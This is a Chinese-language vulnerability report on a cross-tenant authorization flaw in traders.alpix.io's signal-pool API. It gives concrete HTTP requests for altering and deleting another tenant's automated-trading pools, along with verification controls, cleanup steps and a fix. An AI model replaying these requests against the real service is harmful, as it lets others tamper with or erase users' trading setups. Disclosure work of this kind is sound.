# traders.alpix.io — /api/v2.1/signal-pools/{pool_id} 跨租户写与删（BOLA write/delete）

## 结论
自服务对象路由 PATCH 与 DELETE 都只按 `pool_id` 定位对象，**不校验调用者 `tenant_id` / `created_by`**。
任意已登录、非管理员（`is_admin=false`）的租户可以：
- 改写他人 `is_global=false` 信号池的 `name`、`strategy_ids`（策略集合）、`symbols`（标的集合）、`enabled`（启停）；
- 直接 **DELETE** 掉他人的信号池对象（生命周期被第三方终结）。

响应中的 `updated_by_address` 变成验证者钱包，受害者会话独立回读可见同一变更 → 真实落库，非回显。
信号池是驱动自动交易的配置对象（策略 / 标的 / 启停），故此漏洞等价于第三方可任意改写或终止他人的自动交易决策，属完整性 → 资金影响面。

读侧同类问题见 `alpix-traders-signal-pools-pool-id-bola-cross-tenant-read`（GET，medium）。

## 前置
- 两把可 SIWE 自注册的钱包会话（`POST /api/v2.1/auth/nonce` → 签名 → `/api/v2.1/auth/verify` → `alpix_session` Cookie），
  A = 验证者租户、B = 受害租户，分属不同 tenant，两者 `whoami.is_admin=false`（必须非管理员，否则无法排除管理员豁免）。
- B 已创建至少一个私有信号池：`POST /api/v2.1/signal-pools`，`is_global=false`、`enabled=false`、零资金、
  `trigger={"kind":"manual_only"}`、**不接交易所账户**；记下 UUID `pool_id`、`created_by_address`。
- 直连目标（`curl --noproxy '*'` 或 `requests(trust_env=False)`）；走代理会改写源 IP 或返回代理页 → 假阴性。
- 请求间隔 ≥2.5s，UA 用固定标记，便于事后区分验证流量。

## 复现

### 0) 基线
```http
GET /api/v2.1/signal-pools/<POOL_ID> HTTP/2
Host: traders.alpix.io
Cookie: alpix_session=<B_SESSION>
Accept: application/json
```
→ `200`：
```json
{"pool_id":"<POOL_ID>","name":"<B_POOL_NAME>","enabled":false,"is_global":false,
 "trigger":{"kind":"manual_only"},"strategy_ids":["preset-btc-only-solo-claude"],
 "symbols":["PERP_BTC_USDC"],"cooldown_seconds":60,"max_envelopes_per_minute":1,
 "created_by_address":"<B_WALLET>","updated_by_address":"<B_WALLET>"}
```
记下 `name` / `enabled` / `strategy_ids` / `symbols` / `updated_by_address` 作为回溯判据。

### 1) 跨租户改策略 / 标的 / 启停（A 的 Cookie，B 的对象）
```http
PATCH /api/v2.1/signal-pools/<POOL_ID> HTTP/2
Host: traders.alpix.io
Cookie: alpix_session=<A_SESSION>
Content-Type: application/json

{"strategy_ids":["preset-consensus-3model"]}
```
→ `200`，响应 `strategy_ids=["preset-consensus-3model"]`、`updated_by_address=<A_WALLET>`。

同样成功：
```json
{"symbols":["PERP_ETH_USDC"]}   → 200 symbols 变更
{"enabled":true}                → 200 enabled=true；再 {"enabled":false} → 200 enabled=false
```
建议逐字段、单字段发，别一次全改 —— 便于定位哪个字段被接受。

### 2) 受害者回读（实锤关键）
用 **B 自己的会话** GET 同一 URL → `200`，看到 A 写入的 `strategy_ids` / `symbols` / `enabled`，
且 `updated_by_address=<A_WALLET>`。只看到 A 的 200 响应不算实锤（可能只是路由回显请求体）。

### 3) 跨租户删除（生命周期）
```http
POST /api/v2.1/signal-pools        Cookie: <B_SESSION>
Content-Type: application/json

{"name":"<B_DISPOSABLE>","enabled":false,"trigger":{"kind":"manual_only"},
 "strategy_ids":["preset-btc-only-solo-claude"],"symbols":["PERP_BTC_USDC"],
 "cooldown_seconds":60,"max_envelopes_per_minute":1}
```
→ `201`，拿到一次性池 `pool_id`。

```http
DELETE /api/v2.1/signal-pools/<RANDOM_UUID>   Cookie: <A_SESSION>   Content-Type: application/json   {}
```
→ `404 {"detail":"Signal pool '<RANDOM_UUID>' not found"}`（阴性基线：不是路由恒 204）

```http
DELETE /api/v2.1/signal-pools/<B_DISPOSABLE_ID>   Cookie: <A_SESSION>   Content-Type: application/json   {}
```
→ `204 No Content`；随后 `B GET` 同 id → `404 not found`，且 B 的集合 `GET /api/v2.1/signal-pools` 中该池消失。
**删除只在 B 新建的一次性池上做，绝不对真实用户对象执行。**

### 4) 其他阴性对照
| 请求 | 预期 | 说明 |
|---|---|---|
| A PATCH/DELETE 随机 uuid | `404 {"detail":"Signal pool '…' not found"}` | 成功依赖他人对象真实存在 |
| 同 URL 无 Cookie | `401 no_session_cookie` | 路由需认证，缺陷在认证后的归属校验 |
| A GET 集合 `/api/v2.1/signal-pools` | 仅 A 自己的池 | 集合端点按租户过滤 ⇒ 对象级 handler 遗漏 |
| B 的池 `is_global=true` 或 `created_by=A` | 必须避免 | 公共池 / 自己的池不算访问控制验证 |

### 5) 恢复现场
```http
PATCH /api/v2.1/signal-pools/<POOL_ID>  Cookie: <A_SESSION>
{"strategy_ids":["<原值>"],"symbols":["<原值>"],"enabled":false}
PATCH /api/v2.1/signal-pools/<POOL_ID>  Cookie: <B_SESSION>
{"name":"<B_POOL_NAME>"}
```
两次均 `200`；最终 B GET 确认全字段回基线、`updated_by_address` 回到 `<B_WALLET>`（仅 `updated_at` 前进）。
被删除的一次性池不需要恢复（本身就是判生命周期用的）。

## 判据（同时满足）
1. 受害池 `is_global=false`、`created_by_address` 属他人，验证者 `is_admin=false`；
2. A 的 PATCH（或 DELETE）被接受，且 **B 会话回读**能看到变更 / 对象 404；
3. 随机 pool_id → 404、集合端点按租户隔离、非全局池，排除“路由恒成功 / 数据本就公开 / 管理员豁免”。

## 常见失败原因
- 只看 A 的 200 响应，没做受害者回读 → 无法区分回显与落库。
- 用管理员会话 → 无法区分权限豁免与归属校验缺失。
- pool_id 是 `is_global=true` 公共池或自己的池 → 不算。跨租户读侧（见 read 条目）可用于取得真实 UUID。
- DELETE 带 `Content-Type: application/json` 却空 body → Fastify 先返回 `400 FST_ERR_CTP_EMPTY_JSON_BODY`；发 `{}` 或不带该头。
- 没带 Cookie / Cookie 属于别的域 / 已过期 → 401。该产品登出不吊销服务端会话，旧 Cookie 仍可用，别误判。
- 走本地/平台代理 → 代理页或 TLS 重置，误判接口不存在；加 `--noproxy '*'`。
- 在真实用户池上改 `enabled` / `strategy_ids` / `symbols` 或删真实对象 → 严禁；先 `name` 定性，语义字段与删除只用自建零资金一次性对象。

## 影响
- 完整性：可把他人自动交易池的策略换掉（如换成多模型共识策略）、标的换成另一品种、启停任意翻转；
- 可用性 / 业务：可删除他人的策略对象，令其自动交易配置消失；
- 前置条件只是知道目标 `pool_id`（UUID），而跨租户读侧漏洞（同一 API 的 GET）可直接取得他人 pool_id → 读 + 写 + 删组合为完整的跨租户控制链。

## 修复方向
handler 内按归属过滤：`WHERE pool_id=? AND (tenant_id=? OR (is_global=true AND <允许写全局池的角色>))`，
写与删统一要求 `created_by = caller`；不存在与无权使用一致的外部语义（均 404），避免枚举。